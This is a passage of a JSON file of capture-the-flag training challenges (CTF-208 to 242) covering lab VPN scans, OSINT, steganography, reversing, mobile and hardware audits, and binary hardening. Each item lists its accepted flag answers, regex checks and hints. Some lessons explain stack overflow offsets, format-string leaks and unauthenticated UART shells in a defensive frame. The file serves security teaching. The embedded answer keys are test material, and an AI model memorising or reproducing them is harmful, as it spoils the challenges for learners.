      ],
      "actionPatterns": [
        "^(patch\\s+vpn\\s+killswitch|ufw\\s+default\\s+deny\\s+outgoing)$"
      ],
      "actionExample": "patch vpn killswitch",
      "hint": "Execute live command: patch vpn killswitch",
      "toolHint": "patch",
      "lesson": "A strict egress kill-switch prevents clearnet IP leaks if a VPN tunnel drops unexpectedly."
    },
    {
      "num": 208,
      "id": "CTF-208",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Virtual Lab #08 — Scan VPN Bastion Gateway (lab-vpn-02)",
      "prompt": "[⚡ LIVE ACTION] Connect your Lab VPN (\"vpn-connect wg0\") and enumerate the bastion gateway LIVE via \"nmap 10.10.24.10\" or \"scan lab-vpn-02\"!",
      "answers": [
        "fs{scan_lab_vpn_02}"
      ],
      "actionPatterns": [
        "^(scan|nmap)(\\s+-[a-z0-9]+)*\\s+(lab-vpn-02(\\.fs\\.local)?|10\\.10\\.24\\.10)$"
      ],
      "actionExample": "scan lab-vpn-02",
      "hint": "Step 1: vpn-connect wg0  |  Step 2: scan lab-vpn-02 (or nmap 10.10.24.10)",
      "toolHint": "scan",
      "lesson": "Enumerating authorized VPN-isolated bastion gateways teaches safe network reconnaissance."
    },
    {
      "num": 209,
      "id": "CTF-209",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Virtual Lab #09 — Live SSH ProxyJump Bastion Hop",
      "prompt": "[⚡ LIVE ACTION] Hop through bastion 10.10.24.10 to internal SIEM node 10.10.60.55 WITHOUT copying your private key onto the bastion! Execute LIVE: \"ssh -J bastion@10.10.24.10 analyst@10.10.60.55\"!",
      "answers": [
        "fs{ssh_proxyjump_ok}"
      ],
      "actionPatterns": [
        "^ssh\\s+-j\\s+\\S+@?(10\\.10\\.24\\.10|lab-vpn-02)\\s+\\S+@?(10\\.10\\.60\\.55|lab-soc-10)$"
      ],
      "actionExample": "ssh -J bastion@10.10.24.10 analyst@10.10.60.55",
      "hint": "Execute live command: ssh -J bastion@10.10.24.10 analyst@10.10.60.55",
      "toolHint": "ssh",
      "lesson": "OpenSSH -J (ProxyJump) forwards encrypted TCP streams cleanly while keeping private keys strictly on your local workstation."
    },
    {
      "num": 210,
      "id": "CTF-210",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Cyber-Range Capstone",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Virtual Lab #10 — Zero-Trust Defense Core Enumeration",
      "prompt": "[⚡ LIVE ACTION] Connect your Lab VPN (\"vpn-connect wg0\") and enumerate the Zero-Trust National Defense Core VM LIVE via \"scan lab-zero-12\" (or \"nmap 10.10.99.99\")!",
      "answers": [
        "fs{scan_lab_zero_12}",
        "zero trust",
        "microsegmentation"
      ],
      "actionPatterns": [
        "^(scan|nmap)(\\s+-[a-z0-9]+)*\\s+(lab-zero-12(\\.fs\\.local)?|10\\.10\\.99\\.99)$"
      ],
      "actionExample": "scan lab-zero-12",
      "hint": "Connect VPN (\"vpn-connect wg0\"), then run: scan lab-zero-12 (or nmap 10.10.99.99)",
      "toolHint": "scan",
      "lesson": "Zero Trust Microsegmentation verifies every identity, workload, and encrypted tunnel continuously."
    },
    {
      "num": 211,
      "id": "CTF-211",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "OSINT // Cert Transparency",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "OSINT #01: Certificate Transparency Hidden SAN Hunt",
      "prompt": "[OSINT LAB] Inspect the TLS certificate for \"lab-vault-01.fs.local\" using built-in \"tls-cert lab-vault-01.fs.local\" to uncover a hidden staging subdomain in Subject Alternative Names (SANs) and capture its FS{...} flag!",
      "answers": [
        "fs{ct_san_9941}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: tls-cert lab-vault-01.fs.local",
      "toolHint": "tls-cert",
      "lesson": "Certificate Transparency logs publicly record every issued TLS certificate — revealing forgotten dev/staging subdomains."
    },
    {
      "num": 212,
      "id": "CTF-212",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "OSINT // ASN & WHOIS",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "OSINT #02: Attacker Exit Relay ASN Correlation",
      "prompt": "[OSINT LAB] Correlate the brute-force IP from auth.log (185.220.101.45) using built-in \"whois-lab 185.220.101.45\" and submit its OSINT Correlation FS{...} flag!",
      "answers": [
        "fs{asn_205100_exit}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: whois-lab 185.220.101.45",
      "toolHint": "whois-lab",
      "lesson": "Checking ASN/WHOIS ownership immediately tells analysts whether an IP belongs to a Tor/VPN exit, cloud host, or residential ISP."
    },
    {
      "num": 213,
      "id": "CTF-213",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "OSINT // Commit Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "OSINT #03: Public Git Commit History Secret Hunt",
      "prompt": "[OSINT LAB] A developer deleted a hardcoded API token in HEAD, thinking it vanished! Inspect commit history via built-in \"git-log\" and capture the leaked token from commit 7c88d10!",
      "answers": [
        "fs{git_hist_7c88}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: git-log and inspect commit 7c88d10.",
      "toolHint": "git-log",
      "lesson": "Deleting a secret in a newer Git commit leaves it forever in commit history — rotate leaked tokens immediately!"
    },
    {
      "num": 214,
      "id": "CTF-214",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "OSINT // DNS Encoding",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "OSINT #04: Passive DNS TXT Base64 Beacon Hunt",
      "prompt": "[OSINT LAB] Query \"dig c2-sync.fs.local\", grab the Base64 TXT payload, and decode it offline with \"b64dec\" to capture the flag!",
      "answers": [
        "fs{osint_dns_txt_b64}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: dig c2-sync.fs.local -> b64dec <txt_value>",
      "toolHint": "dig",
      "lesson": "Adversaries stash stage-1 commands inside DNS TXT records; passive DNS correlation unmasks them cleanly."
    },
    {
      "num": 215,
      "id": "CTF-215",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Stego",
      "domain": "Stego // EXIF Metadata",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Stego #01: Hidden JPEG EXIF User Comment",
      "prompt": "[STEGO LAB] Inspect \"exiftool banner_exif.jpg\" — a Base64 secret hides inside the EXIF User Comment! Decode it offline via \"b64dec\" to capture the flag!",
      "answers": [
        "fs{exif_meta_b64}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: exiftool banner_exif.jpg -> b64dec <User Comment>",
      "toolHint": "exiftool",
      "lesson": "Always inspect EXIF metadata in forensic images AND strip EXIF/GPS tags before publishing photos online!"
    },
    {
      "num": 216,
      "id": "CTF-216",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Stego",
      "domain": "Stego // Zero-Width Unicode",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "Stego #02: Invisible Zero-Width Unicode Extraction",
      "prompt": "[STEGO LAB] Inspect \"memo_zwc.txt\" — it looks normal, yet hides 184 invisible U+200B/U+200C codepoints! Extract them live with built-in \"stego zwc memo_zwc.txt\"!",
      "answers": [
        "fs{zwc_invisible_text}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: stego zwc memo_zwc.txt",
      "toolHint": "stego",
      "lesson": "Zero-width Unicode characters can watermark confidential leaks or hide covert payloads inside plain text."
    },
    {
      "num": 217,
      "id": "CTF-217",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Stego",
      "domain": "Stego // File Carving",
      "missionType": "lab-ctf",
      "difficultyFeel": "Field Ready",
      "title": "Stego #03: Appended Archive After PNG IEND",
      "prompt": "[STEGO LAB] Inspect \"hud_trailer.png\" using built-in \"binwalk hud_trailer.png\" — a hidden ZIP archive was concatenated right after the PNG IEND footer! Submit the carved FS{...} flag!",
      "answers": [
        "fs{png_iend_carved}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: binwalk hud_trailer.png",
      "toolHint": "binwalk",
      "lesson": "Image viewers stop rendering at IEND (PNG) or FFD9 (JPEG), letting hidden archives sit invisibly in trailing bytes."
    },
    {
      "num": 218,
      "id": "CTF-218",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Misc // Field Notes",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Misc #01: Live CTF Investigation Notebook Setup",
      "prompt": "[⚡ LIVE ACTION] Follow the Recommended Beginner Path: record your first live investigation note right inside TTY0 by running \"notes add Checked lab-vault-01 recon\" (any note text works!).",
      "answers": [
        "fs{notes_recorded}"
      ],
      "actionPatterns": [
        "^notes\\s+add\\s+.{3,}$"
      ],
      "actionExample": "notes add Checked lab-vault-01 recon",
      "hint": "Execute live command: notes add <your observation>",
      "toolHint": "notes",
      "lesson": "Professional pentesters and DFIR analysts log every command, hypothesis, and finding systematically."
    },
    {
      "num": 219,
      "id": "CTF-219",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "Misc // Beginner Path",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Misc #02: Review Official 9-Category Beginner Roadmap",
      "prompt": "[⚡ LIVE ACTION] Open TerminalDeck's Built-In Recommended Beginner Path & 9-Category Core Tools Field Manual LIVE by running \"path\" (or \"learn\")!",
      "answers": [
        "fs{beginner_path_read}"
      ],
      "actionPatterns": [
        "^(path|learn|roadmap)$"
      ],
      "actionExample": "path",
      "hint": "Execute live command: path",
      "toolHint": "path",
      "lesson": "Starting with Easy Web, Forensics, OSINT & Misc before tackling Reversing, Pwn & Hardware builds unstoppable momentum."
    },
    {
      "num": 220,
      "id": "CTF-220",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "OSINT",
      "domain": "OSINT // RFC Attribution",
      "missionType": "lab-ctf",
      "difficultyFeel": "Warmup",
      "title": "OSINT #05: Reverse-Shell Infrastructure WHOIS Lookup",
      "prompt": "[OSINT LAB] Look up the cron reverse-shell IP (198.51.100.77) via built-in \"whois-lab 198.51.100.77\" and submit its FS{...} OSINT flag!",
      "answers": [
        "fs{whois_as64512_77}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: whois-lab 198.51.100.77",
      "toolHint": "whois-lab",
      "lesson": "Correlating outbound C2 IPs against WHOIS/ASN records distinguishes testnets, bulletproof hosts, and hijacked servers."
    },
    {
      "num": 221,
      "id": "CTF-221",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Stego",
      "domain": "Stego // LSB Bit-Plane",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Stego #04: PNG Least-Significant-Bit Recovery",
      "prompt": "[STEGO LAB] Run \"stego lsb signal_lsb.png\" to extract hidden bits from the RGB least-significant bit planes, then decode the hex stream via \"hex2txt\"!",
      "answers": [
        "fs{lsb_bitplane_01}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: stego lsb signal_lsb.png -> hex2txt <hex>",
      "toolHint": "stego",
      "lesson": "Modifying the least significant bit of pixel channels hides data invisibly to human eyes while remaining detectable via statistical steganalysis."
    },
    {
      "num": 222,
      "id": "CTF-222",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Stego",
      "domain": "Stego // Audio Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Stego #05: WAV 18kHz Spectrogram Morse Decode",
      "prompt": "[STEGO LAB] Inspect \"exiftool radar_audio.wav\" to read the 18kHz spectrogram Morse tone, then decode it with \"morse-dec\"!",
      "answers": [
        "stego wave",
        "stegowave"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: exiftool radar_audio.wav -> morse-dec <morse>",
      "toolHint": "exiftool",
      "lesson": "Ultrasonic audio spectrograms and RIFF chunks can carry hidden messages outside normal hearing range."
    },
    {
      "num": 223,
      "id": "CTF-223",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Stego",
      "domain": "Stego // Audio Carving",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Stego #06: WAV RIFF LIST/INFO Chunk Carving",
      "prompt": "[STEGO LAB] Scan \"radar_audio.wav\" with built-in \"binwalk radar_audio.wav\" to inspect its hidden LIST/INFO metadata chunk and capture the FS{...} flag!",
      "answers": [
        "fs{wav_spectro_18k}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: binwalk radar_audio.wav",
      "toolHint": "binwalk",
      "lesson": "Binary container formats like RIFF/WAV, PNG, and PDF support arbitrary auxiliary metadata chunks."
    },
    {
      "num": 224,
      "id": "CTF-224",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Reversing",
      "domain": "Reversing // Static Math",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Reversing #01: ELF64 License Serial Equation",
      "prompt": "[REVERSING LAB] Inspect \"license_check.elf\" using \"objdump license_check.elf\" (or \"decompile license_check.elf\"). Solve the exact integer x where (x * 3) + 42 == 357 and submit FS{REV_MATH_<x>}!",
      "answers": [
        "fs{rev_math_105}",
        "105"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: decompile license_check.elf -> solve (357 - 42) / 3 = 105 -> flag FS{REV_MATH_105}",
      "toolHint": "objdump",
      "lesson": "Reading basic x86-64 arithmetic (imul, add, cmp) lets reverse engineers understand validation logic without brute-forcing."
    },
    {
      "num": 225,
      "id": "CTF-225",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Reversing",
      "domain": "Reversing // Python Bytecode",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Reversing #02: Obfuscated Python Dropper Bytecode",
      "prompt": "[REVERSING LAB] Inspect \"obf_dropper.py\" via \"decompile obf_dropper.py\" (or \"objdump obf_dropper.py\"), reverse the string (\"[:: -1]\") via \"rev\", then decode with \"b64dec\"!",
      "answers": [
        "fs{py_bytecode_rev}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: decompile obf_dropper.py -> rev <str> -> b64dec <out>",
      "toolHint": "decompile",
      "lesson": "Decompiling Python bytecode and unwrapping string slices exposes hidden dropper payloads safely without executing them."
    },
    {
      "num": 226,
      "id": "CTF-226",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Reversing",
      "domain": "Reversing // Static XOR",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Reversing #03: Stripped ELF XOR Config Loop",
      "prompt": "[REVERSING LAB] Inspect \"xor_vault.bin\" via \"objdump xor_vault.bin\" — find the XOR key in register BL (0x4D) and decrypt .rodata enc_bytes using \"xor 0x4D <hex>\"!",
      "answers": [
        "fs{rev_xor_4d}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: objdump xor_vault.bin -> xor 0x4d <enc_bytes>",
      "toolHint": "objdump",
      "lesson": "Spotting single-byte XOR decryption loops in disassembly lets analysts extract embedded C2 configs statically."
    },
    {
      "num": 227,
      "id": "CTF-227",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Mobile & Hardware",
      "domain": "Mobile & Hardware // Android",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Mobile #01: Android APK Manifest & Strings Audit",
      "prompt": "[MOBILE LAB] Audit \"fintech_lab.apk\" using \"apk-inspect fintech_lab.apk\" — spot android:debuggable=\"true\", exported WebView, and decode api_pin_hash_b64 via \"b64dec\"!",
      "answers": [
        "fs{apk_exported_false}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: apk-inspect fintech_lab.apk -> b64dec <api_pin_hash_b64>",
      "toolHint": "apk-inspect",
      "lesson": "Static APK analysis (AndroidManifest.xml + resources) catches exported components, debuggable flags, and embedded secrets immediately."
    },
    {
      "num": 228,
      "id": "CTF-228",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Mobile & Hardware",
      "domain": "Mobile & Hardware // iOS",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Mobile #02: iOS Info.plist ATS & Keychain Audit",
      "prompt": "[MOBILE LAB] Audit \"ios_wallet.plist\" via \"plist-inspect ios_wallet.plist\" — spot NSAllowsArbitraryLoads=true, weak Keychain accessibility, and decode LabAuditToken via \"rot13\"!",
      "answers": [
        "fs{ios_ats_strict}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: plist-inspect ios_wallet.plist -> rot13 <LabAuditToken>",
      "toolHint": "plist-inspect",
      "lesson": "Keep App Transport Security (ATS) strictly enabled and store secrets with kSecAttrAccessibleWhenUnlockedThisDeviceOnly."
    },
    {
      "num": 229,
      "id": "CTF-229",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Mobile & Hardware",
      "domain": "Mobile & Hardware // IoT BLE",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Hardware #01: Smart-Lock BLE GATT Unauthenticated Audit",
      "prompt": "[HARDWARE LAB] Inspect \"smartlock_ble.gatt\" via \"firmware-inspect smartlock_ble.gatt\" — spot the unauthenticated WRITE_WITHOUT_RESPONSE characteristic and decode Char 0xFF12 via \"b32dec\"!",
      "answers": [
        "fs{ble_gatt_auth}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: firmware-inspect smartlock_ble.gatt -> b32dec <Char 0xFF12 value>",
      "toolHint": "firmware-inspect",
      "lesson": "BLE IoT devices must require LE Secure Connections bonding + cryptographic challenge-response nonces on write characteristics."
    },
    {
      "num": 230,
      "id": "CTF-230",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Mobile & Hardware",
      "domain": "Mobile & Hardware // Router FW",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Hardware #02: Router Firmware UART & NV_RAM Extraction",
      "prompt": "[HARDWARE LAB] Inspect \"router_fw_v2.bin\" via \"firmware-inspect router_fw_v2.bin\" — spot the unauthenticated 115200-baud UART root shell and decode NV_RAM_KEY via \"hex2txt\"!",
      "answers": [
        "fs{uart_115200_lock}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: firmware-inspect router_fw_v2.bin -> hex2txt <NV_RAM_KEY>",
      "toolHint": "firmware-inspect",
      "lesson": "Hardening embedded hardware requires disabling production UART shells, blowing JTAG/SWD debug fuses, and signing firmware images."
    },
    {
      "num": 231,
      "id": "CTF-231",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Pwn",
      "domain": "Pwn // Binary Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Pwn Defense #01: ELF Mitigation Checksec Audit",
      "prompt": "[BINARY DEFENSE] Run built-in \"checksec legacy_auth.elf\" to inspect its compiler protections (RELRO, Stack Canary, NX, PIE) and submit its AUDIT_FLAG!",
      "answers": [
        "fs{checksec_no_canary_nx}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: checksec legacy_auth.elf",
      "toolHint": "checksec",
      "lesson": "Always inspect binaries with checksec — missing NX, Stack Canary, PIE, and Full RELRO turn memory bugs into critical compromises."
    },
    {
      "num": 232,
      "id": "CTF-232",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Pwn",
      "domain": "Pwn // Binary Defense",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Pwn Defense #02: Live Compiler Hardening Flag Patch",
      "prompt": "[⚡ LIVE ACTION] Harden \"legacy_auth.elf\" with Stack Canary, NX, PIE, and Full RELRO (-fstack-protector-strong -Wl,-z,relro,-z,now -fPIE -pie) LIVE via \"patch compiler hardened-elf\"!",
      "answers": [
        "fs{patch_compiler_hardened}"
      ],
      "actionPatterns": [
        "^patch\\s+compiler\\s+hardened-elf$"
      ],
      "actionExample": "patch compiler hardened-elf",
      "hint": "Execute live command: patch compiler hardened-elf",
      "toolHint": "patch",
      "lesson": "Modern compiler hardening flags provide powerful defense-in-depth against memory corruption bugs."
    },
    {
      "num": 233,
      "id": "CTF-233",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Pwn",
      "domain": "Pwn // Binary Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "Pwn Defense #03: Stack Frame Offset Math (gdb-lab)",
      "prompt": "[BINARY DEFENSE] Inspect \"gdb-lab legacy_auth.elf\" — examine the stack frame distance from username[48] (rbp-0x40) to is_admin (rbp-0x10) to understand why unbounded gets() corrupts adjacent variables, then submit the AUDIT_FLAG!",
      "answers": [
        "fs{stack_offset_48}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: gdb-lab legacy_auth.elf",
      "toolHint": "gdb-lab",
      "lesson": "Understanding stack layout proves why replacing unbounded gets()/strcpy() with bounded fgets()/strlcpy() or Rust is essential."
    },
    {
      "num": 234,
      "id": "CTF-234",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Pwn",
      "domain": "Pwn // Binary Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "Pwn Defense #04: Format-String Vulnerability Audit",
      "prompt": "[BINARY DEFENSE] Inspect \"checksec fmt_logger.elf\" AND \"gdb-lab fmt_logger.elf\" — spot why passing user_input directly to printf(user_input) leaks stack pointers, and submit the safe-fix AUDIT_FLAG!",
      "answers": [
        "fs{fmt_str_safe_s}",
        "fs{gdb_fmt_literal}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: checksec fmt_logger.elf  OR  gdb-lab fmt_logger.elf",
      "toolHint": "checksec",
      "lesson": "Always supply a compile-time literal format specifier printf(\"%s\", buf) and compile with -Wformat-security."
    },
    {
      "num": 235,
      "id": "CTF-235",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Pwn",
      "domain": "Pwn // Binary Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "Pwn Defense #05: 16-Bit Integer Overflow Wrap Audit",
      "prompt": "[BINARY DEFENSE] Inspect \"checksec alloc_calc.elf\" AND \"gdb-lab alloc_calc.elf\" — trace how uint16_t (16385 * 4) wraps modulo 65536 down to 4 bytes, and submit the AUDIT_FLAG!",
      "answers": [
        "fs{int16_wrap_4bytes}",
        "fs{checked_mul_safe}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: checksec alloc_calc.elf  OR  gdb-lab alloc_calc.elf",
      "toolHint": "gdb-lab",
      "lesson": "Use checked integer arithmetic (__builtin_mul_overflow / Rust checked_mul) before every heap allocation calculation."
    },
    {
      "num": 236,
      "id": "CTF-236",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Reversing",
      "domain": "Reversing // WebAssembly",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "Reversing #04: WASM Gate Dual-Cipher Reverse",
      "prompt": "[REVERSING LAB] Inspect \"wasm_gate.wasm\" via \"decompile wasm_gate.wasm\" — invert the validation pipeline (Atbash -> Caesar -9) offline and wrap the recovered word in FS{...}!",
      "answers": [
        "fs{wasm_lock}",
        "wasm_lock"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: decompile wasm_gate.wasm -> atbash <target> -> caesar -9 <out> -> flag FS{WASM_LOCK}",
      "toolHint": "decompile",
      "lesson": "Client-side WebAssembly logic is fully inspectable by analysts — never trust client-only gate checks for server secrets."
    },
    {
      "num": 237,
      "id": "CTF-237",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Pwn",
      "domain": "Reversing // Live Memory Safety",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Reversing #05: Live Memory-Safe Language Migration Policy",
      "prompt": "[⚡ LIVE ACTION] Adopt CISA/NSA memory-safety guidance by migrating the unsafe C parser service to Rust/WebAssembly sandboxing LIVE via \"patch parser rust-safe\"!",
      "answers": [
        "fs{patch_parser_rust}"
      ],
      "actionPatterns": [
        "^patch\\s+parser\\s+rust-safe$"
      ],
      "actionExample": "patch parser rust-safe",
      "hint": "Execute live command: patch parser rust-safe",
      "toolHint": "patch",
      "lesson": "Memory-safety bugs drive ~70% of critical CVEs — adopting Rust or bounds-checked runtimes kills entire vulnerability classes."
    },
    {
      "num": 238,
      "id": "CTF-238",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Mobile & Hardware",
      "domain": "Mobile & Hardware // Hardware Lock",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Hardware #03: Live Production UART & JTAG Fuse Lock",
      "prompt": "[⚡ LIVE ACTION] Earlier \"firmware-inspect router_fw_v2.bin\" revealed an unauthenticated UART root shell! Blow debug fuses & disable UART root shell LIVE via \"patch hardware lock-uart-jtag\"!",
      "answers": [
        "fs{patch_hw_uart}"
      ],
      "actionPatterns": [
        "^patch\\s+hardware\\s+lock-uart-jtag$"
      ],
      "actionExample": "patch hardware lock-uart-jtag",
      "hint": "Execute live command: patch hardware lock-uart-jtag",
      "toolHint": "patch",
      "lesson": "Locking JTAG/SWD debug interfaces and disabling UART shells prevents trivial physical firmware extraction."
    },
    {
      "num": 239,
      "id": "CTF-239",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Mobile & Hardware",
      "domain": "Mobile & Hardware // BLE Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Hardware #04: Live BLE LE Secure Connections Bonding",
      "prompt": "[⚡ LIVE ACTION] Require cryptographic pairing + replay-resistant nonces on BLE characteristic 0xFF11 LIVE via \"patch ble require-bonding\"!",
      "answers": [
        "fs{patch_ble_bond}"
      ],
      "actionPatterns": [
        "^patch\\s+ble\\s+require-bonding$"
      ],
      "actionExample": "patch ble require-bonding",
      "hint": "Execute live command: patch ble require-bonding",
      "toolHint": "patch",
      "lesson": "Enforcing BLE LE Secure Connections bonding with nonces blocks unauthorized wireless replay commands."
    },
    {
      "num": 240,
      "id": "CTF-240",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Mobile & Hardware",
      "domain": "Mobile & Hardware // iOS Hardening",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Mobile #03: Live iOS ATS Strict HTTPS Enforcement",
      "prompt": "[⚡ LIVE ACTION] Earlier \"plist-inspect ios_wallet.plist\" found NSAllowsArbitraryLoads=true! Enforce strict App Transport Security HTTPS LIVE via \"patch ios ats-strict\"!",
      "answers": [
        "fs{patch_ios_ats}"
      ],
      "actionPatterns": [
        "^patch\\s+ios\\s+ats-strict$"
      ],
      "actionExample": "patch ios ats-strict",
      "hint": "Execute live command: patch ios ats-strict",
      "toolHint": "patch",
      "lesson": "Keeping iOS ATS enabled prevents cleartext HTTP leaks and enforces TLS 1.2+/1.3 certificate validation."
    },
    {
      "num": 241,
      "id": "CTF-241",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Stego",
      "domain": "Stego // Metadata OPSEC",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Stego #07: Live Image Upload EXIF Strip Pipeline",
      "prompt": "[⚡ LIVE ACTION] Earlier \"exiftool banner_exif.jpg\" showed hidden EXIF comments! Enable automatic server-side EXIF/GPS stripping on all uploaded images LIVE via \"patch media strip-exif\"!",
      "answers": [
        "fs{patch_media_exif}"
      ],
      "actionPatterns": [
        "^patch\\s+media\\s+strip-exif$"
      ],
      "actionExample": "patch media strip-exif",
      "hint": "Execute live command: patch media strip-exif",
      "toolHint": "patch",
      "lesson": "Re-encoding uploads and stripping EXIF metadata protects user privacy (GPS coordinates) and removes embedded stego/polyglot blobs."
    },
    {
      "num": 242,
      "id": "CTF-242",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "OSINT",
      "domain": "OSINT // Full Chain Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "ELITE OSINT Boss: Multi-Source Infrastructure Correlation",
